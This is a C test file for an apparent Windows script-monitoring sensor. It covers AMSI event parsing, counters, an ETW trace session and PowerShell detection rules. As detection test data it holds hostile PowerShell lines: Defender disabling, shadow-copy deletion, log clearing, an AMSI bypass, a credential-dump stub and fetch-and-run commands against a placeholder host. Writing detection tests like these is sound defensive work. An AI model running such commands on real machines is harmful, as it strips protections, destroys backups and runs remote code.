/* How many scripts Windows shows the antivirus (src/scripts.c): an event read byte by byte, broken
 * ones, the numbers and their file; and, where the test is elevated, a trace session of its own
 * name: what PowerShell runs is counted, it is taken over, it rests while nobody reads, it ends.
 * Then what the rules are shown of a script, what is written down of it, and the six rules.
 * Usage: scripts_test <scratch folder> <rules file> [<folder>]. The scripts it starts say a word, no
 * more; the ones the rules are about are only read, as text. Run it in the test VM. With a folder, every
 * .ps1 and .psm1 under it is held against the rules as well (read, not run), and the ones that match are named. */
#include <windows.h>
#define SC_SESSION L"sheepdog-scripts-test"
#include "../../src/sheepdog.h"
static int test_tell(const SdEvent* e, const char* text);
#define SC_TELL(e, text) test_tell(e, text)
#define SC_ROOM_SECS 1
#include "../../src/scripts.c"
#include "t.h"

static unsigned char g_b[80000];
static size_t g_n;
static void raw(const void* p, size_t n) { memcpy(g_b + g_n, p, n); g_n += n; }
static void num(unsigned v) { raw(&v, 4); }
static void wide(const wchar_t* s) { raw(s, (wcslen(s) + 1) * 2); }
/* an event as amsi.dll writes it */
static size_t event(int pointer, unsigned result, const wchar_t* app, const wchar_t* name, const wchar_t* text, unsigned whole) {
    unsigned char zero[33] = { 0 };
    g_n = 0;
    raw("\1\2\3\4\5\6\7", (size_t)pointer); raw("\1", 1); num(result); wide(app); wide(name);
    num((unsigned)wcslen(text) * 2); num(whole ? whole : (unsigned)wcslen(text) * 2); raw(text, wcslen(text) * 2); raw(zero, 33);
    return g_n;
}
static long long today(int what) { long long v; AcquireSRWLockExclusive(&g_sc_lock); v = sc_day()->n[what]; ReleaseSRWLockExclusive(&g_sc_lock); return v; }

/* a program run to its end, without a window */
static HANDLE begin(const char* cmd) {
    STARTUPINFOA si; PROCESS_INFORMATION pi; char c[2000];
    memset(&si, 0, sizeof si); si.cb = sizeof si; sd_copy(c, sizeof c, cmd);
    if (!CreateProcessA(NULL, c, NULL, NULL, FALSE, CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) return NULL;
    CloseHandle(pi.hThread);
    return pi.hProcess;
}
static void run(const char* cmd) { HANDLE h = begin(cmd); if (h) { WaitForSingleObject(h, 60000); CloseHandle(h); } }
static int wait_for(int what, long long more_than, int ms) {
    ULONGLONG end = GetTickCount64() + (ULONGLONG)ms;
    while (GetTickCount64() < end) { if (today(what) > more_than) return 1; Sleep(100); }
    return today(what) > more_than;
}
/* the service of this moment: begins, and goes (what a new process would begin with is put back) */
static void on(void) { g_sc_stop = 0; g_sc_reader = INVALID_PROCESSTRACE_HANDLE; g_sc_session = 0; g_sc_thread = CreateThread(NULL, 0, sc_thread, NULL, 0, NULL); Sleep(1500); }
static void off(void) { sc_rest(); CloseHandle(g_sc_thread); g_sc_thread = NULL; }
static int there(void) { ScProps s; sc_props(&s); return ControlTraceW(0, SC_SESSION, &s.p, EVENT_TRACE_CONTROL_QUERY) == ERROR_SUCCESS; }
/* what Windows put aside on the disk for readers that are not there */
static long long kept_on_disk(void) {
    WIN32_FIND_DATAW fd; long long n = 0;
    HANDLE f = FindFirstFileW(L"C:\\Windows\\System32\\LogFiles\\WMI\\RtBackup\\*sheepdog-scripts-test*", &fd);
    if (f == INVALID_HANDLE_VALUE) return -1;
    do n += (long long)fd.nFileSizeHigh << 32 | fd.nFileSizeLow; while (FindNextFileW(f, &fd));
    FindClose(f);
    return n;
}
#define PS "powershell.exe -NoProfile -NonInteractive -Command "
#define SAY(word) PS "\"Invoke-Expression ('Write-Output ' + '" word "')\""

/* ---- the rules ---- */
static SdRuleSet* g_rs;
static char g_dir[500], g_hits[16384], g_told_text[4000];
static SdEvent g_told;
static int g_told_n, g_room = 1;

/* the event and its text go through the engine; what was written down is in g_hits */
static void judge(const SdEvent* e, const char* text) {
    static SdEngine g;
    SdSink sink;
    SdEvent other;
    char path[600];
    char* d;
    snprintf(path, sizeof path, "%s\\scripts-alerts.jsonl", g_dir);
    DeleteFileA(path);
    memset(&g, 0, sizeof g); memset(&sink, 0, sizeof sink); memset(&other, 0, sizeof other);
    sink_open(&sink, path, 0);
    g.rs = g_rs; g.sink = &sink;
    sd_copy(other.category, sizeof other.category, "dns_query");        /* the sensor's next event */
    if (e) engine_inject_text(e, text);
    engine_on_event(&other, &g);
    sink_close(&sink);
    d = sd_file_tail(path, 200000);
    sd_copy(g_hits, sizeof g_hits, d ? d : "");
    free(d);
    DeleteFileA(path);
}
static int test_tell(const SdEvent* e, const char* text) {
    if (!g_room) return 0;
    g_told = *e; g_told_n++;
    sd_copy(g_told_text, sizeof g_told_text, text);
    if (g_rs) judge(e, text);
    return 1;
}
/* A script as it comes from Windows, looked at. cut = only its first `cut` letters came. */
static void look(const wchar_t* s, const wchar_t* path, unsigned cut) {
    static unsigned char b[2100000];
    ScEvent e;
    ScItem* it;
    size_t n = wcslen(s);
    memset(&e, 0, sizeof e);
    memcpy(b, s, n * 2);
    e.result = 1; e.text = b; e.whole = (unsigned)n * 2; e.size = cut ? cut * 2 : e.whole;
    e.name = (const unsigned char*)path; e.name_size = (unsigned)(wcslen(path) + 1) * 2; e.named = path[0] != 0;
    sd_copy(e.app, sizeof e.app, "PowerShell_C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe_10.0.26100.1");
    g_told_n = 0; g_hits[0] = g_told_text[0] = 0;
    if (sc_put(&e, 4, 0) && (it = sc_take(0)) != NULL) { sc_look(it); free(it); }
}
static int hit(const char* id) { char t[100]; snprintf(t, sizeof t, "\"rule_id\":\"%s\"", id); return strstr(g_hits, t) != NULL; }
static int one(const wchar_t* s, const char* id) {      /* exactly this rule */
    const char* p;
    int n = 0;
    look(s, L"", 0);
    for (p = g_hits; (p = strstr(p, "\"rule_id\":")) != NULL; p++) n++;
    if (id ? n == 1 && hit(id) : n == 0) return 1;
    printf("        %d rules, asked with '%.300s'\n", n, g_told_text);
    return 0;
}

/* a text that is there already, as the rules see it */
static void shown(const char* text) {
    SdEvent e;
    memset(&e, 0, sizeof e);
    sd_copy(e.category, sizeof e.category, SD_SCRIPT_CATEGORY);
    sc_field(&e, SD_SCRIPT_FIELD, "");
    judge(&e, text);
}

static long g_files, g_asked, g_matched;
static ULONGLONG g_slowest;
static void through(const wchar_t* dir) {
    WIN32_FIND_DATAW fd;
    wchar_t p[1200];
    HANDLE f;
    _snwprintf(p, 1200, L"%ls\\*", dir); p[1199] = 0;
    f = FindFirstFileW(p, &fd);
    if (f == INVALID_HANDLE_VALUE) return;
    do {
        const wchar_t* ext = wcsrchr(fd.cFileName, '.');
        if (fd.cFileName[0] == '.' || (fd.dwFileAttributes & FILE_ATTRIBUTE_REPARSE_POINT)) continue;
        _snwprintf(p, 1200, L"%ls\\%ls", dir, fd.cFileName); p[1199] = 0;
        if (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) through(p);
        else if (ext && (!_wcsicmp(ext, L".ps1") || !_wcsicmp(ext, L".psm1")) && !fd.nFileSizeHigh && fd.nFileSizeLow && fd.nFileSizeLow <= SC_FILE_MAX) {
            HANDLE h = CreateFileW(p, GENERIC_READ, 7, NULL, OPEN_EXISTING, 0, NULL);
            unsigned char* b = (unsigned char*)malloc(fd.nFileSizeLow);
            DWORD n = 0;
            size_t len = 0;
            wchar_t* w = NULL;
            char* runs = NULL;
            ULONGLONG t0 = GetTickCount64();
            if (h != INVALID_HANDLE_VALUE) { ReadFile(h, b, fd.nFileSizeLow, &n, NULL); CloseHandle(h); }
            if (n) w = sc_letters(b, n, CP_UTF8, &len);
            g_files++;
            if (w && sd_script_look(w, len, 0, &runs) == SD_SCRIPT_RUNS) {
                static SdEvent e;       /* (folders in folders: not on the stack) */
                const char* q = g_hits;
                memset(&e, 0, sizeof e);
                sd_copy(e.category, sizeof e.category, SD_SCRIPT_CATEGORY);
                sc_field(&e, SD_SCRIPT_FIELD, "");
                g_asked++;
                judge(&e, runs);
                if (g_hits[0]) { g_matched++; printf("  note  %ls\n", p); }
                while ((q = strstr(q, "\"rule_id\":\"")) != NULL) { q += 11; printf("          %.*s\n", (int)strcspn(q, "\""), q); }
            }
            free(runs); free(w); free(b);
            if (GetTickCount64() - t0 > g_slowest) g_slowest = GetTickCount64() - t0;
        }
    } while (FindNextFileW(f, &fd));
    FindClose(f);
}

/* what the rules are shown, what is written down, the six rules, a long script and its file */
static void rules(const char* file, const char* folder) {
    static wchar_t big[60000];
    wchar_t path[600];
    FILE* f;
    size_t i;
    int n;
    g_rs = (SdRuleSet*)calloc(1, sizeof *g_rs);
    if (!g_rs || rules_load(file, g_rs) <= 0) { CHECK(0, "the rules could not be read"); return; }
    sd_script_rules(g_rs);

    CHECK(one(L"Set-MpPreference -DisableRealtimeMonitoring $true", "ps_script_defender_disable") && one(L"set-mppreference `\n  -DisableIOAVProtection 1", "ps_script_defender_disable")
          && one(L"$p = @{ DisableRealtimeMonitoring = $true }; Set-MpPreference @p", "ps_script_defender_disable"), "the antivirus switched off: in one line, in two, by a table");
    CHECK(one(L"Set-MpPreference -ScanScheduleDay 1", NULL) && one(L"Get-MpPreference | select DisableRealtimeMonitoring", NULL), "...another setting, or only asked about: nothing");
    CHECK(one(L"Get-WmiObject Win32_ShadowCopy | ForEach-Object { $_.Delete() }", "ps_script_shadow_delete") && one(L"gcim ('Win32_Shadow'+'Copy') | Remove-CimInstance", "ps_script_shadow_delete"),
          "the backup copies deleted, also with the name put together");
    CHECK(one(L"$g=[Drawing.Graphics]::FromImage($b); $g.CopyFromScreen(0,0,0,0,$b.Size)", "ps_script_screen") && one(L"$g.('Copy'+'FromScreen')(0,0,0,0,$b.Size)", "ps_script_screen")
          && one(L"# CopyFromScreen takes the picture\nGet-Date", NULL), "a picture of the screen; only spoken of: nothing");
    CHECK(one(L"Get-CimInstance Win32_ShadowCopy | Format-Table", NULL), "...only listed: nothing");
    CHECK(one(L"Cl`ear-Event`Log -LogName Security", "ps_script_log_clear") && one(L"wevtutil  cl  System", "ps_script_log_clear") && one(L"Get-EventLog System -Newest 5", NULL), "a log cleared; read: nothing");
    CHECK(one(L"$t = Add-Type -MemberDefinition '[DllImport(\"dbghelp.dll\")] public static extern bool MiniDumpWriteDump();' -Name x -PassThru", "ps_script_credential_dump"),
          "the memory of a program written out, by a function of Windows");
    CHECK(one(L"[Ref].Assembly.GetType('System.Management.Automation.Am'+'siUtils')", "ps_script_amsi_off"), "the antivirus kept from seeing");
    CHECK(one(L"[Ref].Assembly.GetType('System.Management.Automation.Tracing.PSEtw'+'LogProvider')", "ps_script_log_off") && one(L"Get-WinEvent -LogName Microsoft-Windows-PowerShell/Operational -MaxEvents 5", NULL), "Windows kept from recording; the records read: nothing");
    CHECK(one(L"iex (iwr https://x.example/a).Content", "ps_script_download_run") && one(L"(New-Object Net.WebClient).DownloadString('http://x.example/') | IEX", "ps_script_download_run")
          && one(L"& ([scriptblock]::Create((irm https://x.example/a)))", "ps_script_download_run"), "fetched and run");
    CHECK(one(L"Invoke-WebRequest https://x.example/a.zip -OutFile a.zip", NULL) && one(L"Invoke-Expression 'Get-Date'", NULL), "...only fetched, or only run: nothing");
    look(L"iex (iwr https://x.example/a)", L"C:\\Program Files\\WindowsPowerShell\\Modules\\PowerShellGet\\1.0.0.1\\PSModule.psm1", 0);
    CHECK(g_told_n == 1 && !g_hits[0], "...by the part of Windows that installs modules: nothing");
    look(L"iex (iwr https://x.example/a)", L"C:\\Users\\a\\Program Files\\WindowsPowerShell\\Modules\\PowerShellGet\\PSModule.psm1", 0);
    CHECK(hit("ps_script_download_run"), "...by one that only has its name: found");

    {
        ScEvent e;
#define NAMED(s) (memset(&e, 0, sizeof e), e.name = (const unsigned char*)s, e.name_size = sizeof s, sc_is_list(&e))
        CHECK(NAMED(L"C:\\a\\b.PSD1") && !NAMED(L"C:\\a\\b.psd1.ps1") && !NAMED(L"C:\\a\\b.psm1") && !NAMED(L"psd1") && !NAMED(L""), "the list of what a module holds is known by the end of its name");
    }

    /* the words alone are not the deed */
    sd_copy(g_told_text, sizeof g_told_text, "");
    CHECK(one(L"# Set-MpPreference -DisableRealtimeMonitoring $true\nGet-Date", NULL) && g_told_n == 0 && one(L"Write-Host 'Clear-EventLog, sekurlsa::, AmsiUtils'", NULL) && g_told_n == 0,
          "in a comment, or a text for the screen: the rules are not even asked");
    i = (size_t)today(N_TEXT);
    look(L"Set-Content a.ps1 @'\niex (iwr https://x.example/a)\n'@", L"", 0);
    CHECK(today(N_LOOKED) > 0 && g_told_n == 0 && (size_t)today(N_TEXT) == i + 1, "written into a file: counted, not asked about");

    /* what is written down */
    look(L"Clear-EventLog System", L"C:\\a b\\\x65e5.ps1", 0);
    CHECK(strstr(g_hits, "\"ScriptBlockText\":\" Clear-EventLog System \"") && strstr(g_hits, "a b") && strstr(g_hits, "\"ProcessId\":\"4\"") && !strstr(g_hits, "ScriptCut"), "the text and its file");
    CHECK(sd_event_get(&g_told, "Image") && strstr(sd_event_get(&g_told, "Image"), "powershell.exe") && !strstr(sd_event_get(&g_told, "Image"), "_10"), "the program, by its own word where Windows cannot tell");
    wcscpy(big, L"$a = Get-SecretName\n");
    for (i = 0; i < 1500; i++) wcscat(big, L"Get-Thing \x65e5\x672c; ");
    wcscat(big, L"Clear-EventLog System; ");
    for (i = 0; i < 1500; i++) wcscat(big, L"Get-Other \x65e5\x672c; ");
    look(big, L"", 0);
    {
        const char* v = strstr(g_hits, "\"ScriptBlockText\":\"");
        const char* end = v ? strchr(v + 19, '"') : NULL;
        CHECK(v && end && end - v < 2100 && end - v > 1500 && strstr(v, " ... ") && strstr(v, "Clear-EventLog System") && !strstr(v, "SecretName"), "of a long one what stands around the words (%d bytes)", v && end ? (int)(end - v - 19) : -1);
    }
/* (another rule than above: of one rule 20 in a minute are written down, detect.c) */
#define GONE(s, word) (shown(" " s "; [AmsiUtils] "), hit("ps_script_amsi_off") && strstr(g_hits, "***") && strstr(g_hits, "[AmsiUtils]") && !strstr(g_hits, word))
    CHECK(GONE("$password = 'hunter2'", "hunter2") && GONE("$Password='hunter2'", "hunter2") && GONE("net use x: -Password hunter2", "hunter2") && GONE("Connect-X -Pass \"hunter2 x\"", "hunter2"), "a password is put out of sight");
    CHECK(GONE("ConvertTo-SecureString 'hunter2' -AsPlainText -Force", "hunter2") && GONE("ConvertTo-SecureString -AsPlainText -Force 'hunter2'", "hunter2") && GONE("ConvertTo-SecureString -String hunter2 -AsPlainText", "hunter2"), "...given to SecureString, before the word or behind it");
    CHECK(GONE("irm x -Headers @{ Authorization = 'Bearer hunter2' }", "hunter2") && GONE("irm x -Headers @{ \"X-Api-Key\" = \"hunter2\" }", "hunter2") && GONE("$h['Authorization'] = \"Basic hunter2\"", "hunter2"), "...in the head of a request");
    CHECK(GONE("$c = 'DefaultEndpointsProtocol=https;AccountName=a;AccountKey=hunter2==;x=1'", "hunter2") && GONE("irm 'https://a:hunter2@x.example/'", "hunter2") && GONE("irm 'https://x.example/?sv=1&sig=hunter2'", "hunter2")
          && GONE("New-Object Net.NetworkCredential('me', 'hunter2')", "hunter2"), "...in a connection string, an address, a credential");
    CHECK(GONE("$token = 'hunter2 \xE6\x97\xA5'", "hunter2") && strstr(g_hits, "$token"), "the name of it stays");
    look(L"$password = Read-Host; Clear-EventLog $password", L"", 0);
    CHECK(hit("ps_script_log_clear"), "a word for a secret does not keep a rule from matching");
    CHECK(!hit("xx") && g_told_n == 1, "...and the rules are asked once");

    /* only the beginning came */
    for (big[0] = 0, i = 0; i < 1100; i++) wcscat(big, L"# sixteen letter\n");
    wcscat(big, L"Clear-EventLog System\n");
    look(big, L"", 16384);
    CHECK(!g_told_n, "behind the end of what came: not seen");
    snprintf(g_told_text, sizeof g_told_text, "%s\\long.ps1", g_dir);
    GetFullPathNameA(g_told_text, sizeof g_told_text, g_hits, NULL);
    MultiByteToWideChar(CP_ACP, 0, g_hits, -1, path, 600);
    f = _wfopen(path, L"wb");
    if (f) { fprintf(f, "\xef\xbb\xbf%ls", big); fclose(f); }
    i = (size_t)today(N_FILE);
    look(big, path, 16384);
    CHECK(hit("ps_script_log_clear") && (size_t)today(N_FILE) == i + 1 && !strstr(g_hits, "ScriptCut"), "...read from its file");
    big[3] = 'X';
    look(big, path, 16384);
    CHECK(!g_told_n, "a file that begins another way is not taken");
    wcsncpy(big, L"Clear-EventLog System;\n", 23);
    look(big, path, 16384);
    CHECK(hit("ps_script_log_clear") && strstr(g_hits, "\"ScriptCut\":\"yes\""), "...and it says that only the beginning is known");
    f = _wfopen(path, L"wb");
    if (f) { fputs("\xff\xfe", f); fwrite(big, 2, wcslen(big), f); fclose(f); }
    look(big, path, 16384);
    CHECK(hit("ps_script_log_clear") && !strstr(g_hits, "ScriptCut"), "a file in UTF-16");
    _wremove(path);
    look(big, L"\\\\server.example\\x\\long.ps1", 16384);
    look(big, L"C:\\Windows\\win.ini:x", 16384);
    look(big, L"C:", 16384);
    CHECK(hit("ps_script_log_clear") && strstr(g_hits, "ScriptCut"), "a place in the network, a stream, half a place: not read");

    /* no room */
    g_room = 0; i = (size_t)today(N_FULL);
    look(L"Clear-EventLog System", L"", 0); look(L"[AmsiUtils]", L"", 0);
    CHECK(!g_told_n && g_sc_told_n == 2 && (size_t)today(N_FULL) == i, "no room with the rules: they wait, and the next one is looked at all the same");
    g_room = 1; sc_tell();
    CHECK(g_told_n == 2 && !g_sc_told_n && strstr(g_told_text, "AmsiUtils"), "...and go in their turn");
    g_room = 0;
    look(L"Clear-EventLog System", L"", 0); Sleep(SC_ROOM_SECS * 1000 + 50); sc_tell();
    CHECK(!g_told_n && !g_sc_told_n && (size_t)today(N_FULL) == i + 1, "...not for ever: counted");
    for (n = 0; n < SC_TOLD + 3; n++) look(L"Clear-EventLog System", L"", 0);
    CHECK(g_sc_told_n == SC_TOLD && (size_t)today(N_FULL) == i + 4, "...and not without end");
    Sleep(SC_ROOM_SECS * 1000 + 50); sc_tell();
    g_room = 1;
    {
        ScEvent e;
        ScItem* it;
        int ok = 0;
        memset(&e, 0, sizeof e); e.name = (const unsigned char*)L""; e.name_size = 2; e.text = (const unsigned char*)L"x"; e.size = e.whole = 2;
        for (i = 0; i < SC_QUEUE + 20; i++) ok += sc_put(&e, 4, 0);
        CHECK(ok == SC_QUEUE, "%d wait at most", ok);
        while ((it = sc_take(0)) != NULL) { ok--; free(it); }
        CHECK(ok == 0 && g_sc_q_bytes == 0, "...and all come out again");
        e.text = (const unsigned char*)calloc(1, 32768); e.size = e.whole = 32768;
        for (i = 0; e.text && i < SC_QUEUE; i++) ok += sc_put(&e, 4, 0);
        CHECK(ok == SC_QUEUE_BYTES / 32768, "...of long ones %d", ok);
        while ((it = sc_take(0)) != NULL) { ok--; free(it); }
        CHECK(ok == 0 && g_sc_q_bytes == 0, "...and out again");
        free((void*)e.text);
    }
    {   /* other rules while a script is looked at: no rule, no question */
        SdRuleSet* none = (SdRuleSet*)calloc(1, sizeof *none);
        sd_script_rules(none);
        look(L"Clear-EventLog System", L"", 0);
        CHECK(!g_told_n, "without such rules nothing is asked");
        sd_script_rules(g_rs);
        free(none);
    }
    if (folder) {
        wchar_t w[600];
        ULONGLONG t0 = GetTickCount64();
        MultiByteToWideChar(CP_ACP, 0, folder, -1, w, 600);
        through(w);
        printf("  note  %ld scripts under %s: %ld asked about, %ld matched, %llu ms, the slowest %llu ms\n", g_files, folder, g_asked, g_matched, GetTickCount64() - t0, g_slowest);
    }
}

static void show(void) { ScProps s; sc_props(&s); if (ControlTraceW(0, SC_SESSION, &s.p, EVENT_TRACE_CONTROL_QUERY) == ERROR_SUCCESS)
    printf("  note  the session as Windows has it: mode %08lx, buffers of %lu KB, %lu of them, file '%ls'\n", s.p.LogFileMode, s.p.BufferSize, s.p.NumberOfBuffers, s.file); }

int main(int argc, char** argv) {
    ScEvent e;
    ScDay d[4], got[SC_DAYS];
    char path[600];
    size_t n, i;
    int bad;
    snprintf(path, sizeof path, "%s\\scripts.tsv", argc > 1 ? argv[1] : ".");
    sd_copy(g_dir, sizeof g_dir, argc > 1 ? argv[1] : ".");
    if (argc > 3) { rules(argv[2], argv[3]); return FINISH("scripts_test"); }

    /* --- one event --- */
    n = event(8, 1, L"PowerShell_C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe_10.0.26100.1", L"C:\\a\\b.ps1", L"Write-Output 1", 0);
    CHECK(sc_read(g_b, n, 8, &e) && e.size == 28 && e.whole == 28 && e.named && e.result == 1 && sc_kind(e.app) == SC_PS && memcmp(e.text, L"Write", 10) == 0, "a script of PowerShell, from a file");
    n = event(4, 32768, L"JScript", L"", L"x", 90000);
    CHECK(sc_read(g_b, n, 4, &e) && !e.named && e.whole > e.size && e.result == 32768 && sc_kind(e.app) == SC_WSH, "a 32-bit program, no name, cut, stopped");
    CHECK(sc_kind("PowerShell_C:\\Program Files\\PowerShell\\7\\pwsh.exe_7.6.11.500") == SC_PS7 && sc_kind("VBScript") == SC_WSH && sc_kind("OFFICE_VBA") == SC_OFFICE && sc_kind("DotNet") == SC_NET && sc_kind("") == SC_OTHER && sc_kind("Else") == SC_OTHER, "who asks");
    n = event(8, 1, L"\x65e5\x672c\n", L"", L"", 0);
    CHECK(sc_read(g_b, n, 8, &e) && strcmp(e.app, "???") == 0 && e.size == 0, "letters of other scripts and control characters in a name; an empty text");

    /* --- broken ones: cut off anywhere, lengths that lie --- */
    n = event(8, 1, L"PowerShell", L"n", L"text", 0);
    for (bad = 0, i = 0; i < n - 33; i++) {
        unsigned char* c = (unsigned char*)malloc(i ? i : 1);
        memcpy(c, g_b, i);
        bad += sc_read(c, i, 8, &e);
        free(c);
    }
    CHECK(bad == 0 && sc_read(g_b, n - 33, 8, &e), "cut off at each byte: never taken before its text is whole");
    n = event(8, 1, L"A", L"", L"text", 0);
    memset(g_b + 8 + 1 + 4 + 4 + 2, 0xff, 4);
    CHECK(!sc_read(g_b, n, 8, &e), "a length of 4 GB is refused");
    CHECK(!sc_read(g_b, n, 0, &e) && !sc_read(g_b, 0, 8, &e), "...and so is nothing");
    memset(g_b, 'x', sizeof g_b);
    CHECK(!sc_read(g_b, 65535, 8, &e), "a name without an end");

    /* --- the numbers --- */
    n = event(8, 1, L"PowerShell", L"n", L"one and the same", 0); sc_read(g_b, n, 8, &e);
    sc_count(&e, 12, 1000); sc_count(&e, 40, 2000); sc_count(&e, 3, 2000 + SC_SAME_MS);
    CHECK(today(N_ALL) == 3 && today(N_PS) == 3 && today(N_NAMED) == 3 && today(N_SAME) == 1 && today(N_KB) == 3 && today(N_LATE) == 40 && today(N_MINUTE) == 2, "three times the same, one of them within ten minutes");

    /* --- the file --- */
    memset(d, 0, sizeof d);
    d[0].day = 20261230; d[0].n[N_ALL] = 7; d[0].n[N_CPU] = 9; d[1].day = 20261231; d[1].n[N_ALL] = 5000000000LL;
    CHECK(sc_save(path, d, 2) && sc_load(path, got, SC_DAYS) == 2 && got[0].day == d[0].day && got[1].day == d[1].day && !memcmp(d[0].n, got[0].n, sizeof d[0].n) && !memcmp(d[1].n, got[1].n, sizeof d[1].n), "written and read back");
    { FILE* f = fopen(path, "ab"); fprintf(f, "rubbish\n20260101\t1\n-5\t1\n20270101"); for (i = 0; i < N_COUNT; i++) fprintf(f, "\t2"); fprintf(f, "\n"); fclose(f); }
    { FILE* f = fopen(path, "ab"); fprintf(f, "20270102"); for (i = 0; i < SC_FIRST; i++) fprintf(f, "\t3"); fprintf(f, "\n"); fclose(f); }
    CHECK(sc_load(path, got, SC_DAYS) == 4 && got[3].n[N_ALL] == 3 && got[3].n[N_CPU] == 3 && got[3].n[N_LOOKED] == 0 && got[3].n[N_LOOK_MS] == 0, "a line of the version before, with fewer numbers, is kept");
    CHECK(sc_load(path, got, 3) == 3 && got[2].day == 20270102, "...and the newest stay");
    { FILE* f = fopen(path, "wb"); fprintf(f, "20261230"); for (i = 0; i < N_COUNT; i++) fprintf(f, "\t1"); fprintf(f, "\n20261231"); for (i = 0; i < N_COUNT; i++) fprintf(f, "\t1"); fprintf(f, "\n20270101"); for (i = 0; i < N_COUNT; i++) fprintf(f, "\t2"); fprintf(f, "\n"); fclose(f); }
    CHECK(sc_load(path, got, SC_DAYS) == 3 && got[2].day == 20270101 && sc_load(path, got, 2) == 2 && got[0].day == 20261231, "lines that are none are left out; the oldest go first");
    remove(path);
    CHECK(sc_load(path, got, SC_DAYS) == 0 && !sc_save("Z:\\no\\such\\place", d, 1), "no file, no place for one");
    for (i = 0; i < SC_DAYS + 3; i++) { AcquireSRWLockExclusive(&g_sc_lock); if (i) g_sc_days[g_sc_n - 1].day = 20200102 + (int)i; sc_day(); ReleaseSRWLockExclusive(&g_sc_lock); }
    CHECK(g_sc_n == SC_DAYS && g_sc_days[SC_DAYS - 1].day == sc_today(), "no more than so many days are kept");

    memset(g_sc_days, 0, sizeof g_sc_days); g_sc_n = 0;
    rules(argc > 2 ? argv[2] : "rules\\sheepdog.rules", NULL);

    /* --- the real thing --- */
    if (!test_is_elevated()) SKIP("the trace session needs an elevated test");
    else {
        long long was, before;
        HANDLE early, across;
        ULONGLONG t0;
        sd_scripts_end();
        early = begin(PS "\"Start-Sleep 14; 1..5 | % { Invoke-Expression 'Write-Output early' }\"");
        Sleep(3000);
        memset(g_sc_days, 0, sizeof g_sc_days); g_sc_n = 0;
        on();
        CHECK(today(N_NEW) == 1 && there(), "a session is made");
        printf("  note  programs that had the part loaded before it: %lld\n", today(N_BEFORE));
        run(SAY("hello"));
        CHECK(wait_for(N_PS, 1, 8000), "what PowerShell runs is counted (%lld)", today(N_PS));
        t0 = GetTickCount64();
        run(PS "\"1..400 | % { Invoke-Expression ('Write-Output ' + $_) }\"");
        CHECK(wait_for(N_ALL, 400, 10000), "400 in a row: %lld are here, %llu ms", today(N_ALL), GetTickCount64() - t0);
        Sleep(1500);
        was = today(N_ALL);
        run(PS "\"1..60 | % { Invoke-Expression 'Write-Output same' }\"");
        Sleep(3000);
        before = today(N_ALL) - was;
        was = today(N_ALL);
        run(PS "\"1..60 | % { Invoke-Expression ('Write-Output differs' + $_) }\"");
        CHECK(wait_for(N_ALL, was + 59, 8000), "60 that differ: %lld are here (60 times the same: %lld, PowerShell shows a text once)", today(N_ALL) - was, before);
        printf("  note  60 that differ: %lld; 60 times the same: %lld\n", today(N_ALL) - was, before);
        sc_write();
        printf("  note  late %lld ms, lost %lld, most in a minute %lld, reading took %lld ms, %lld KB\n", today(N_LATE), today(N_LOST), today(N_MINUTE), today(N_CPU), today(N_KB));
        CHECK(today(N_BROKEN) == 0 && today(N_LOST) == 0, "none broken, none lost");
        WaitForSingleObject(early, 30000); CloseHandle(early);

        across = begin(PS "\"Start-Sleep 12; Invoke-Expression ('Write-Output ' + 'across')\"");
        Sleep(2500);
        off();
        CHECK(there(), "the service goes, the session stays");
        show();
        was = today(N_ALL);
        run(PS "\"1..3000 | % { Invoke-Expression ('Write-Output ' + $_ + (' '*2000)) }\"");      /* 12 MB nobody reads */
        printf("  note  kept on the disk while nobody reads: %lld bytes (-1 = no file)\n", kept_on_disk());
        early = begin(PS "\"Start-Sleep 5; Invoke-Expression ('Write-Output ' + 'between')\"");      /* begun while no service runs */
        Sleep(1500);
        on();
        CHECK(today(N_TAKEN) == 1 && today(N_NEW) == 1, "the next service takes it over (taken %lld, new %lld, ended %lld)", today(N_TAKEN), today(N_NEW), today(N_ENDED));
        Sleep(1000);
        before = today(N_ALL);
        CHECK(before - was < 20, "what ran while nobody read did not wait for us (%lld)", before - was);
        WaitForSingleObject(early, 30000); CloseHandle(early);
        CHECK(wait_for(N_ALL, before, 5000), "a program begun between the two is seen (%lld)", today(N_ALL) - before);
        WaitForSingleObject(across, 30000); CloseHandle(across);
        Sleep(1500);
        printf("  note  after the one that lived through it: %lld\n", today(N_ALL) - before);

        /* switched off by somebody else, then ended by somebody else */
        EnableTraceEx2(g_sc_session, &SC_AMSI, EVENT_CONTROL_CODE_DISABLE_PROVIDER, 0, 0, 0, 0, NULL);
        CHECK(!sc_is_on(g_sc_session, NULL), "switched off: noticed");
        sc_switch(g_sc_session, 1);
        CHECK(sc_is_on(g_sc_session, NULL), "...and on again");
        was = today(N_NEW);
        sd_scripts_end();
        CHECK(wait_for(N_NEW, was, 8000) && today(N_ENDED) == 1 && there(), "ended by somebody else: begun again (new %lld, ended %lld, taken %lld, there %d)", today(N_NEW), today(N_ENDED), today(N_TAKEN), there());
        Sleep(500);
        was = today(N_ALL);
        run(SAY("again"));
        CHECK(wait_for(N_ALL, was, 6000), "...and it counts");
        off();
        sd_scripts_end();
        CHECK(!there(), "the removal: nothing stays");
        printf("  note  on the disk after the end: %lld\n", kept_on_disk());
    }
    return FINISH("scripts_test");
}
